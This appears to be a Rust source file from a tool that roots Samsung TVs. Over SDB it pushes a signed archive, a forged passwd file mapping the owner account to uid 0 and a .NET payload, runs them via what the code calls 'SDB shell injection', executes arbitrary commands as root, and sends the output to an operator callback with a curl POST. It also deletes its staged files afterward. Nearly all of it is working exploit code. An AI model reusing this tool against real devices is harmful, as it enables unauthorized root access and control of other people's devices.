use crate::callback::{SaveSink, CALLBACK_PORT};
use crate::config::{AppConfig, EMBEDDED_PAYLOAD};
use crate::model::{CleanupReport, DeviceProfile, ProfileMethod, RootProof};
use crate::sdb::SdbClient;
use chrono::Utc;
use flate2::write::GzEncoder;
use flate2::Compression;
use rand::Rng;
use std::fs;
use std::path::PathBuf;
use std::process::Command;
use std::thread;
use std::time::{Duration, Instant};
use tempfile::TempDir;

pub const STAGING_ROOT: &str = "/home/owner/share/tmp/sdk_tools";
pub const ON_DEMAND: &str = "/home/owner/share/tmp/sdk_tools/on-demand";
const PAYLOAD_DLL_NAME: &str = "SamsungTvArchiveRoot.dll";

#[derive(Clone, Debug)]
pub struct UploadFile {
    pub remote_name: String,
    pub bytes: Vec<u8>,
}

#[derive(Clone, Debug)]
pub struct RootRequest {
    pub host: String,
    pub host_ip: String,
    pub sdb_path: PathBuf,
    pub sdb_port: u16,
    pub launch_timeout_s: u64,
    pub verify_cleanup: bool,
    pub payload_override: Option<PathBuf>,
    pub uploads: Vec<UploadFile>,
    pub output_timeout_s: u64,

    pub methods: Vec<ProfileMethod>,
}

impl RootRequest {
    pub fn from_config(config: &AppConfig, sdb_path: PathBuf) -> Self {
        Self {
            host: config.host.clone(),
            host_ip: config.resolved_host_ip(),
            sdb_path,
            sdb_port: config.sdb_port,
            launch_timeout_s: config.launch_timeout_s,
            verify_cleanup: config.verify_cleanup,
            payload_override: config.payload_path_opt(),
            uploads: Vec::new(),
            output_timeout_s: 35,
            methods: Vec::new(),
        }
    }

    pub fn with_profile(mut self, profile: Option<&DeviceProfile>) -> Self {
        if let Some(p) = profile {
            self.methods = p.effective_methods();
        }
        self
    }

    pub fn with_methods(mut self, methods: Vec<ProfileMethod>) -> Self {
        if !methods.is_empty() {
            self.methods = methods;
        }
        self
    }
}

pub fn default_method(runtime: &str) -> ProfileMethod {
    ProfileMethod {
        id: "archive-root".to_string(),
        runtime: runtime.to_string(),
        payload: None,
        priority: 10,
        firmware_contains: Vec::new(),
        notes: String::new(),
    }
}

fn random_package() -> String {
    format!("archive-root-{:016x}", rand::thread_rng().gen::<u64>())
}

fn openssl(args: &[&str]) -> Result<(), String> {
    let output = Command::new("openssl")
        .args(args)
        .output()
        .map_err(|e| format!("run openssl: {e}"))?;
    if !output.status.success() {
        return Err(format!(
            "openssl {} failed: {}",
            args.first().copied().unwrap_or(""),
            String::from_utf8_lossy(&output.stderr).trim()
        ));
    }
    Ok(())
}

fn runtime_config(runtime: &str) -> String {
    let (tfm, version, roll_forward) = if runtime.starts_with("3.1") {
        ("netcoreapp3.1", "3.1.0", "LatestPatch")
    } else {
        ("net6.0", "6.0.0", "Major")
    };
    serde_json::json!({
        "runtimeOptions": {
            "tfm": tfm,
            "rollForward": roll_forward,
            "framework": {"name": "Microsoft.NETCore.App", "version": version}
        }
    })
    .to_string()
}

pub fn build_launch_script(pkg: &str, body: &str, sink_url: Option<&str>) -> String {
    let staging = format!("{STAGING_ROOT}/{pkg}");
    let body = body.replace("__YKTVROOT_STAGING__", &staging);
    let sink_url = sink_url.unwrap_or("");
    format!(
        r#"#!/bin/sh
MARK="YKTVROOT_{pkg}"
OUT=/tmp/yktvroot_{pkg}.txt
SINK_URL="{sink_url}"
{{
  echo "=== YKTVROOT_MARK=$MARK ==="
  echo "=== YKTVROOT_UID ==="
  /usr/bin/id 2>&1
  echo "=== YKTVROOT_STATUS ==="
  grep -E '^(Uid|Gid|CapEff|CapPrm|NoNewPrivs):' /proc/self/status 2>&1
  echo "=== YKTVROOT_SMACK ==="
  cat /proc/self/attr/current 2>&1
  echo "=== YKTVROOT_CMD_BEGIN ==="
  ( {body}
  )
  echo "=== YKTVROOT_CMD_END ==="
}} > "$OUT" 2>&1
if [ -n "$SINK_URL" ]; then
  CURL=""
  for c in /usr/bin/curl /bin/curl; do [ -x "$c" ] && CURL="$c" && break; done
  if [ -n "$CURL" ]; then
    "$CURL" -s -m 15 -X POST --data-binary "@$OUT" "$SINK_URL" >/dev/null 2>&1
  fi
fi
cp "$OUT" "{staging}/probe_out.txt" 2>/dev/null
chmod 644 "{staging}/probe_out.txt" 2>/dev/null
rm -f "$OUT" 2>/dev/null
exit 0
"#
    )
}

fn make_archive(launch_script: &[u8]) -> Result<Vec<u8>, String> {
    let encoder = GzEncoder::new(Vec::new(), Compression::default());
    let mut builder = tar::Builder::new(encoder);
    let mut header = tar::Header::new_gnu();
    header.set_size(launch_script.len() as u64);
    header.set_mode(0o600);
    header.set_mtime(0);
    header.set_cksum();
    builder
        .append_data(&mut header, "launch.sh", launch_script)
        .map_err(|e| format!("tar append: {e}"))?;
    let encoder = builder
        .into_inner()
        .map_err(|e| format!("tar finish: {e}"))?;
    encoder.finish().map_err(|e| format!("gzip finish: {e}"))
}

struct StagedArtifacts {
    _tmp: TempDir,
    archive: PathBuf,
    signature: PathBuf,
}

fn prepare_artifacts(
    pkg: &str,
    body: &str,
    payload: &[u8],
    runtime: &str,
    sink_url: Option<&str>,
) -> Result<StagedArtifacts, String> {
    let tmp = tempfile::Builder::new()
        .prefix("yktvroot-archive-")
        .tempdir()
        .map_err(|e| format!("create temp dir: {e}"))?;
    let dir = tmp.path().to_path_buf();
    let private = dir.join("private.pem");
    let public = dir.join("public.pem");
    let priv_s = private.to_string_lossy().to_string();
    let pub_s = public.to_string_lossy().to_string();
    openssl(&[
        "genpkey",
        "-algorithm",
        "RSA",
        "-pkeyopt",
        "rsa_keygen_bits:2048",
        "-out",
        &priv_s,
    ])?;
    openssl(&["pkey", "-in", &priv_s, "-pubout", "-out", &pub_s])?;
    fs::write(
        dir.join("passwd"),
        "owner:x:0:0:owner:/home/owner:/bin/sh\n",
    )
    .map_err(|e| format!("write passwd: {e}"))?;
    fs::write(
        dir.join("SamsungTvArchiveRoot.runtimeconfig.json"),
        runtime_config(runtime) + "\n",
    )
    .map_err(|e| format!("write runtimeconfig: {e}"))?;
    fs::write(dir.join(PAYLOAD_DLL_NAME), payload).map_err(|e| format!("write payload: {e}"))?;

    let launch = build_launch_script(pkg, body, sink_url);
    let archive_bytes = make_archive(launch.as_bytes())?;
    let archive = dir.join(format!("{pkg}.tar.gz"));
    let signature = dir.join(format!("{pkg}.tar.gz.signature"));
    fs::write(&archive, &archive_bytes).map_err(|e| format!("write archive: {e}"))?;
    let arch_s = archive.to_string_lossy().to_string();
    let sig_s = signature.to_string_lossy().to_string();
    openssl(&["dgst", "-sha256", "-sign", &priv_s, "-out", &sig_s, &arch_s])?;
    openssl(&[
        "dgst",
        "-sha256",
        "-verify",
        &pub_s,
        "-signature",
        &sig_s,
        &arch_s,
    ])?;
    Ok(StagedArtifacts {
        _tmp: tmp,
        archive,
        signature,
    })
}

fn cleanup(sdb: &SdbClient, pkg: &str, verify: bool) -> CleanupReport {
    let staging = format!("{STAGING_ROOT}/{pkg}");
    let archive = format!("{ON_DEMAND}/{pkg}.tar.gz");
    let signature = format!("{ON_DEMAND}/{pkg}.tar.gz.signature");
    let mut error: Option<String> = None;
    for cmd in [
        format!("/bin/rm -rf {staging}"),
        format!("/bin/rm -f {archive}"),
        format!("/bin/rm -f {signature}"),
    ] {
        match sdb.inject(&cmd, Duration::from_secs(10)) {
            Ok(_) => {}
            Err(e) => {
                if error.is_none() {
                    error = Some(e);
                }
            }
        }
    }
    thread::sleep(Duration::from_millis(250));
    if !verify {
        return CleanupReport {
            staging_absent: true,
            archive_absent: true,
            signature_absent: true,
            error,
        };
    }
    let check = |path: &str| -> (bool, Option<String>) {
        match sdb.path_exists(path) {
            Ok(exists) => (!exists, None),
            Err(e) => (false, Some(e)),
        }
    };
    let (staging_absent, e1) = check(&staging);
    let (archive_absent, e2) = check(&archive);
    let (signature_absent, e3) = check(&signature);
    let extra = [e1, e2, e3].into_iter().flatten().next();
    if error.is_none() {
        error = extra;
    }
    CleanupReport {
        staging_absent,
        archive_absent,
        signature_absent,
        error,
    }
}

struct PulledOutput {
    text: String,
    launch_seconds: f64,
    source: &'static str,
}

fn extract_section<'a>(text: &'a str, begin: &str, end: &str) -> Option<&'a str> {
    let start = text.find(begin)? + begin.len();
    let rest = &text[start..];
    let stop = rest.find(end)?;
    Some(rest[..stop].trim_matches(['\r', '\n']))
}

pub fn archive_root_exec(
    req: &RootRequest,
    runtime: &str,
    body: &str,
    log: &mut dyn FnMut(&str),
) -> Result<RootProof, String> {
    let methods = if req.methods.is_empty() {
        vec![default_method(runtime)]
    } else {
        req.methods.clone()
    };
    let plan = methods
        .iter()
        .map(|m| format!("{}@{}", m.id, m.runtime))
        .collect::<Vec<_>>()
        .join(" -> ");
    log(&format!("Root method plan: {plan}"));
    let mut errors: Vec<String> = Vec::new();
    let mut last_proof: Option<RootProof> = None;
    for (idx, method) in methods.iter().enumerate() {
        log(&format!(
            "Trying root method {}/{}: {} (runtime {}, priority {})",
            idx + 1,
            methods.len(),
            method.id,
            method.runtime,
            method.priority
        ));
        match method.id.as_str() {
            "archive-root" => match run_archive_root(req, &method.runtime, body, log) {
                Ok(mut proof) => {
                    if proof.authenticated_root {
                        proof.method = format!("{}@{}", method.id, method.runtime);
                        proof.log.push(format!("method={}", proof.method));
                        log(&format!("Root method succeeded: {}", proof.method));
                        return Ok(proof);
                    }
                    log("method archive-root ran but did not verify uid=0; trying next method");
                    errors.push(format!(
                        "{}@{}: uid=0 not verified",
                        method.id, method.runtime
                    ));
                    last_proof = Some(proof);
                }
                Err(e) => {
                    log(&format!(
                        "method {}@{} failed: {e}",
                        method.id, method.runtime
                    ));
                    errors.push(format!("{}@{}: {e}", method.id, method.runtime));
                }
            },
            other => {
                let msg = format!("method '{other}' is not implemented in this build");
                log(&msg);
                errors.push(format!("{other}: not implemented"));
            }
        }
    }
    if let Some(proof) = last_proof {
        return Ok(proof);
    }
    Err(format!("no root method succeeded: {}", errors.join(" | ")))
}

fn run_archive_root(
    req: &RootRequest,
    runtime: &str,
    body: &str,
    log: &mut dyn FnMut(&str),
) -> Result<RootProof, String> {
    let started_utc = Utc::now().format("%Y-%m-%dT%H:%M:%SZ").to_string();
    let pkg = random_package();
    log(&format!("Package: {pkg}"));
    log(&format!(
        "Target: {} (callback host {})",
        req.host, req.host_ip
    ));

    let payload: Vec<u8> = match &req.payload_override {
        Some(path) => {
            fs::read(path).map_err(|e| format!("read payload {}: {e}", path.display()))?
        }
        None => EMBEDDED_PAYLOAD.to_vec(),
    };
    if payload.len() < 2 || &payload[..2] != b"MZ" {
        return Err("payload is not a managed PE/DLL (missing MZ header)".to_string());
    }
    let sdb = SdbClient::new(
        &req.sdb_path,
        &req.host,
        req.sdb_port,
        Duration::from_secs(12),
    );
    log("Connecting SDB...");
    let state = sdb.ensure_ready()?;
    log(&format!("SDB ready ({state}) on {}", sdb.serial()));

    let mut sink = SaveSink::start(&req.host_ip, CALLBACK_PORT)?;
    let sink_url = sink.url();
    log(&format!("Callback /save sink listening on {sink_url}"));

    log(&format!(
        "Generating RSA-2048 key, signed tar.gz and runtime config (net {runtime})..."
    ));
    let artifacts = prepare_artifacts(&pkg, body, &payload, runtime, Some(&sink_url))?;

    let staging = format!("{STAGING_ROOT}/{pkg}");
    let marker = format!("YKTVROOT_MARK=YKTVROOT_{pkg}");
    let stage_result = (|| -> Result<PulledOutput, String> {
        log("Creating staging directories via SDB shell injection...");
        for cmd in [
            format!("/bin/mkdir -p {staging}"),
            format!("/bin/mkdir -p {ON_DEMAND}"),
        ] {
            let res = sdb.inject(&cmd, Duration::from_secs(12))?;
            if res.returncode != 0 {
                log(&format!(
                    "note: mkdir injection rc={} elapsed={:.2}s",
                    res.returncode,
                    res.elapsed.as_secs_f64()
                ));
            }
        }
        let tmp = artifacts._tmp.path();
        let files: Vec<(PathBuf, String)> = vec![
            (
                tmp.join(PAYLOAD_DLL_NAME),
                format!("{staging}/{PAYLOAD_DLL_NAME}"),
            ),
            (
                tmp.join("SamsungTvArchiveRoot.runtimeconfig.json"),
                format!("{staging}/SamsungTvArchiveRoot.runtimeconfig.json"),
            ),
            (tmp.join("public.pem"), format!("{staging}/public.pem")),
            (tmp.join("passwd"), format!("{staging}/passwd")),
            (
                artifacts.archive.clone(),
                format!("{ON_DEMAND}/{pkg}.tar.gz"),
            ),
            (
                artifacts.signature.clone(),
                format!("{ON_DEMAND}/{pkg}.tar.gz.signature"),
            ),
        ];
        for (local, remote) in &files {
            sdb.push(local, remote)?;
            log(&format!("pushed {remote}"));
        }
        for upload in &req.uploads {
            if upload.remote_name.is_empty()
                || !upload
                    .remote_name
                    .chars()
                    .all(|c| c.is_ascii_alphanumeric() || matches!(c, '.' | '_' | '-' | '/'))
            {
                return Err(format!("invalid upload name '{}'", upload.remote_name));
            }
            let local_upload = tmp.join(&upload.remote_name);
            fs::write(&local_upload, &upload.bytes)
                .map_err(|e| format!("write upload temp {}: {e}", local_upload.display()))?;
            let remote_upload = format!("{staging}/{}", upload.remote_name);
            sdb.push(&local_upload, &remote_upload)?;
            log(&format!(
                "pushed {} ({} bytes)",
                remote_upload,
                upload.bytes.len()
            ));
        }

        log("Launching /usr/bin/dotnet SamsungTvArchiveRoot.dll as archive-root...");
        let launch_cmd = format!("/usr/bin/dotnet {staging}/{PAYLOAD_DLL_NAME} {pkg}");
        let launch_timeout = Duration::from_secs(req.launch_timeout_s.max(20));
        let launch = sdb.inject(&launch_cmd, launch_timeout)?;
        let launch_seconds = (launch.elapsed.as_secs_f64() * 1000.0).round() / 1000.0;
        log(&format!(
            "launch injection returned rc={} after {:.2}s",
            launch.returncode, launch_seconds
        ));

        log("Waiting for root output (callback /save, with SDB pull as fallback)...");
        let local_out = tmp.join("probe_out.txt");
        let remote_out = format!("{staging}/probe_out.txt");
        let deadline = Instant::now() + Duration::from_secs(req.output_timeout_s.max(10));
        let mut last_pull_attempt = Instant::now() - Duration::from_secs(10);
        let mut last_pull_ok = false;
        let mut pulled: Option<PulledOutput> = None;
        while Instant::now() < deadline {
            for event in sink.drain_events() {
                log(&event);
            }
            if let Some(text) = sink.take() {
                if text.contains(&marker) {
                    if text.trim().is_empty() {
                        return Err("callback root output is empty".to_string());
                    }
                    log(&format!(
                        "root output received via /save callback ({} bytes)",
                        text.len()
                    ));
                    pulled = Some(PulledOutput {
                        text,
                        launch_seconds,
                        source: "save-sink",
                    });
                    break;
                }
            }

            if last_pull_attempt.elapsed() >= Duration::from_millis(1500) {
                last_pull_attempt = Instant::now();
                if sdb.pull(&remote_out, &local_out).unwrap_or(false) {
                    if let Ok(text) = fs::read_to_string(&local_out) {
                        if text.contains(&marker) {
                            last_pull_ok = true;
                            log(&format!(
                                "root output received via SDB pull ({} bytes)",
                                text.len()
                            ));
                            pulled = Some(PulledOutput {
                                text,
                                launch_seconds,
                                source: "sdb-pull",
                            });
                            break;
                        }
                    }
                }
            }
            thread::sleep(Duration::from_millis(120));
        }
        if let Some(p) = pulled {
            Ok(p)
        } else if last_pull_ok {
            Err("timed out reading root output".to_string())
        } else {
            Err(
                "timed out waiting for root output from /save callback (and SDB pull was refused)"
                    .to_string(),
            )
        }
    })();

    sink.stop();
    let cleanup_report = cleanup(&sdb, &pkg, req.verify_cleanup);
    log(&format!(
        "cleanup: staging_absent={} archive_absent={} signature_absent={} error={:?}",
        cleanup_report.staging_absent,
        cleanup_report.archive_absent,
        cleanup_report.signature_absent,
        cleanup_report.error
    ));

    let pulled = stage_result?;
    log(&format!("root output source: {}", pulled.source));
    let finished_utc = Utc::now().format("%Y-%m-%dT%H:%M:%SZ").to_string();
    let marker_seen = pulled.text.contains(&marker);
    let uid_section = extract_section(
        &pulled.text,
        "=== YKTVROOT_UID ===",
        "=== YKTVROOT_STATUS ===",
    )
    .unwrap_or_default();
    let uid_line = uid_section
        .lines()
        .map(str::trim)
        .find(|l| l.starts_with("uid="))
        .map(str::to_string);
    let status_section = extract_section(
        &pulled.text,
        "=== YKTVROOT_STATUS ===",
        "=== YKTVROOT_SMACK ===",
    )
    .unwrap_or_default();
    let uid_zero = status_section.lines().any(|line| {
        let line = line.trim();
        if !line.starts_with("Uid:") {
            return false;
        }
        let ids: Vec<&str> = line.trim_start_matches("Uid:").split_whitespace().collect();
        ids.len() >= 4 && ids.iter().take(4).all(|v| *v == "0")
    });
    let id_root = uid_line
        .as_deref()
        .map(|l| l.starts_with("uid=0("))
        .unwrap_or(false);
    let authenticated_root = marker_seen && id_root && uid_zero;
    let smack = extract_section(
        &pulled.text,
        "=== YKTVROOT_SMACK ===",
        "=== YKTVROOT_CMD_BEGIN ===",
    )
    .map(|s| s.trim().to_string());
    let command_output = extract_section(
        &pulled.text,
        "=== YKTVROOT_CMD_BEGIN ===",
        "=== YKTVROOT_CMD_END ===",
    )
    .unwrap_or_default()
    .to_string();

    let mut log_lines = Vec::new();
    log_lines.push(format!("package={pkg}"));
    log_lines.push(format!("launch_seconds={:.2}", pulled.launch_seconds));
    log_lines.push(format!("authenticated_root={authenticated_root}"));
    if let Some(uid) = &uid_line {
        log_lines.push(format!("id={uid}"));
    }
    if let Some(s) = &smack {
        log_lines.push(format!("smack={s}"));
    }

    Ok(RootProof {
        target: req.host.clone(),
        package: pkg,
        method: format!("archive-root@{runtime}"),
        started_utc,
        finished_utc,
        launch_seconds: pulled.launch_seconds,
        uid_line,
        smack,
        authenticated_root,
        marker_seen,
        command_output,
        raw_output: pulled.text,
        cleanup: cleanup_report,
        log: log_lines,
    })
}

pub fn root_exec(
    req: &RootRequest,
    runtime: &str,
    command: &str,
    log: &mut dyn FnMut(&str),
) -> Result<RootProof, String> {
    let body = format!("set +e\n{command}\necho\nrc=$?\necho \"__YKTVROOT_RC=$rc\"\n");
    archive_root_exec(req, runtime, &body, log)
}

pub fn telemetry_scan_raw(
    req: &RootRequest,
    runtime: &str,
    log: &mut dyn FnMut(&str),
) -> Result<RootProof, String> {
    let script = crate::telemetry::scan_script();
    archive_root_exec(req, runtime, &script, log)
}

pub fn telemetry_apply_raw(
    req: &RootRequest,
    runtime: &str,
    script: &str,
    log: &mut dyn FnMut(&str),
) -> Result<RootProof, String> {
    archive_root_exec(req, runtime, script, log)
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn launch_script_contains_preamble_and_body() {
        let s = build_launch_script(
            "archive-root-test",
            "echo hello",
            Some("http://192.0.2.10:22000/save"),
        );
        assert!(s.contains("YKTVROOT_archive-root-test"));
        assert!(s.contains("( echo hello"));
        assert!(s.contains("/home/owner/share/tmp/sdk_tools/archive-root-test/probe_out.txt"));
        assert!(s.contains("=== YKTVROOT_UID ==="));
        assert!(s.contains("=== YKTVROOT_STATUS ==="));
        assert!(s.contains("=== YKTVROOT_SMACK ==="));
        assert!(s.contains("http://192.0.2.10:22000/save"));
        assert!(s.contains("--data-binary \"@$OUT\""));
    }

    #[test]
    fn archive_has_launch_sh_member() {
        let bytes = make_archive(b"#!/bin/sh\necho hi\n").unwrap();
        assert!(bytes.starts_with(&[0x1f, 0x8b]));
        let decoder = flate2::read::GzDecoder::new(&bytes[..]);
        let mut archive = tar::Archive::new(decoder);
        let entries: Vec<String> = archive
            .entries()
            .unwrap()
            .filter_map(|e| e.ok())
            .map(|e| e.path().unwrap().to_string_lossy().to_string())
            .collect();
        assert_eq!(entries, vec!["launch.sh"]);
    }

    #[test]
    fn extract_helpers_work() {
        let raw = "=== YKTVROOT_UID ===\nuid=0(owner) gid=0(root)\n=== YKTVROOT_STATUS ===\nUid:\t0\t0\t0\t0\n=== YKTVROOT_SMACK ===\nUser\n=== YKTVROOT_CMD_BEGIN ===\nhello\n=== YKTVROOT_CMD_END ===\n";
        assert_eq!(
            extract_section(raw, "=== YKTVROOT_UID ===", "=== YKTVROOT_STATUS ==="),
            Some("uid=0(owner) gid=0(root)")
        );
        assert_eq!(
            extract_section(
                raw,
                "=== YKTVROOT_CMD_BEGIN ===",
                "=== YKTVROOT_CMD_END ==="
            ),
            Some("hello")
        );
    }
}
